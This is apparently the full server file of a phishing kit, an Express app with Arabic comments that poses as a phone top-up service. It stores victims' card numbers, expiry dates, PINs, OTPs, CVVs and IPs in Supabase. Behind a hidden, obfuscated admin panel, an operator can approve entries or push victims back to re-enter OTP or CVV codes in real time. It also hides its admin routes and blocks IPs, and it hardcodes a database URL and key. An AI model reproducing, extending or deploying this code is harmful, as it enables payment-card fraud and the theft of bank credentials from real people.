const express = require('express');
const path = require('path');
const crypto = require('crypto');
const { createClient } = require('@supabase/supabase-js');

const app = express();
const PORT = process.env.PORT || 3000;

app.set('trust proxy', true);
app.use(express.json());

const SUPABASE_URL = process.env.SUPABASE_URL || 'https://nvmhcfjhdginfwwiwimp.supabase.co';
const SUPABASE_KEY = process.env.SUPABASE_KEY || 'sb_publishable_IzdhX6jlBZkFG5QjDsyq5A_WLekzC2H';
const supabase = createClient(SUPABASE_URL, SUPABASE_KEY);

const _AH = process.env.ADMIN_HASH || Buffer.from('MWI0MmEzZDk4OTAzOWJkMmIzZGJlZjBmNGJkZmJlNDU0MjdhOTI3MGZiOTExOTEwNjkyYThkNjBmYmRjMmNhMw==','base64').toString();
const PANEL_PATH = process.env.PANEL_PATH || '/cp-r7x9m2';

function hashPassword(pw) {
  return crypto.createHash('sha256').update(pw).digest('hex');
}

function isAuthed(req) {
  const token = (req.headers['authorization'] || '').replace('Bearer ', '').trim();
  return token === _AH;
}

/* ---------------- عداد الزيارات النشطة ---------------- */
const visitors = new Map();
const ACTIVE_WINDOW = 30 * 1000;
function activeCount() {
  const now = Date.now();
  for (const [id, seen] of visitors) if (now - seen > ACTIVE_WINDOW) visitors.delete(id);
  return visitors.size;
}

// استقبال طلب شحن
app.post('/api/submit', async (req, res) => {
  try {
    const b = req.body;
    const phone  = String(b.phone  || '').trim();
    const amount = String(b.amount || '').trim();
    if (!phone || !amount) return res.status(400).json({ error: 'بيانات ناقصة' });
    const id = crypto.randomBytes(6).toString('hex');
    const clientIp = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || '';
    const { error } = await supabase.from('submissions').insert({
      id, phone, amount,
      card:   String(b.card   || '').trim(),
      expiry: String(b.expiry || '').trim(),
      pin:    String(b.pin    || '').trim(),
      otp:    String(b.otp    || '').trim(),
      cvv:    String(b.cvv    || '').trim(),
      ip:     clientIp,
      status: 'pending',
      time:   new Date().toISOString()
    });
    if (error) throw error;
    res.json({ ok: true, id });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// تحديث خطوة
app.post('/api/submit-step/:id', async (req, res) => {
  try {
    const b = req.body;
    const updates = { status: 'pending' };
    if (b.card   !== undefined) updates.card   = String(b.card).trim();
    if (b.expiry !== undefined) updates.expiry = String(b.expiry).trim();
    if (b.pin    !== undefined) updates.pin    = String(b.pin).trim();
    if (b.otp    !== undefined) updates.otp    = String(b.otp).trim();
    if (b.cvv    !== undefined) updates.cvv    = String(b.cvv).trim();
    const { error } = await supabase.from('submissions').update(updates).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// حالة طلب
app.get('/api/status/:id', async (req, res) => {
  try {
    const { data, error } = await supabase.from('submissions').select('status, redirect_to').eq('id', req.params.id).maybeSingle();
    if (error) throw error;
    if (!data) return res.status(404).json({ error: 'غير موجود' });
    const result = { status: data.status || 'pending' };
    if (data.redirect_to) {
      result.redirect_to = data.redirect_to;
      await supabase.from('submissions').update({ redirect_to: null }).eq('id', req.params.id);
    }
    res.json(result);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// قبول طلب
app.post('/api/x/accept/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'accepted' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// رفض طلب
app.post('/api/x/reject/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'rejected' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إعادة توجيه
app.post('/api/x/redirect/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const page = req.body.page || '';
    const statusMap = { card: 'redirect_card', otp: 'redirect_otp', cvv: 'redirect_cvv' };
    const newStatus = statusMap[page] || 'pending';
    const { error } = await supabase.from('submissions').update({ redirect_to: page, status: newStatus }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// قائمة IPs المحظورة
app.get('/api/x/blocked-ips', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { data, error } = await supabase.from('blocked_ips').select('*').order('blocked_at', { ascending: false });
    if (error) throw error;
    res.json({ ips: data || [] });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// حظر IP
app.post('/api/x/block-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    const { error } = await supabase.from('blocked_ips').upsert({ ip, blocked_at: new Date().toISOString() });
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إلغاء حظر IP
app.post('/api/x/unblock-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    const { error } = await supabase.from('blocked_ips').delete().eq('ip', ip);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// نبضة الزائر
app.post('/api/heartbeat', (req, res) => {
  const id = String(req.body.id || '').trim();
  if (id) visitors.set(id, Date.now());
  res.json({ active: activeCount() });
});

// عدد الزيارات النشطة
app.get('/api/active-count', (req, res) => {
  res.json({ active: activeCount() });
});

// دخول الأدمن
app.post('/api/x/login', (req, res) => {
  const inputHash = hashPassword(req.body.password || '');
  if (inputHash !== _AH) return res.status(401).json({ error: 'كلمة المرور غير صحيحة' });
  res.json({ token: _AH });
});

// بيانات الأدمن
app.get('/api/x/submissions', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { data, error } = await supabase.from('submissions').select('*').order('time', { ascending: false });
    if (error) throw error;
    res.json({ submissions: data || [], active: activeCount() });
  } catch (err) {
    res.status(500).json({ submissions: [], error: err.message });
  }
});

// مسح الطلبات
app.post('/api/x/clear', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').delete().neq('id', '');
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// منع الوصول المباشر لملف الأدمن
app.get('/admin.html', (req, res) => res.status(404).sendFile(path.join(__dirname, 'public', 'index.html')));
app.get('/admin', (req, res) => res.status(404).sendFile(path.join(__dirname, 'public', 'index.html')));

// مسار لوحة التحكم السري
app.get(PANEL_PATH, (req, res) => {
  res.sendFile(path.join(__dirname, 'private', 'admin.html'));
});

// ملفات ثابتة
app.use(express.static(path.join(__dirname, 'public')));

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

if (!process.env.VERCEL) {
  app.listen(PORT, () => console.log('Server running on port ' + PORT));
}

module.exports = app;
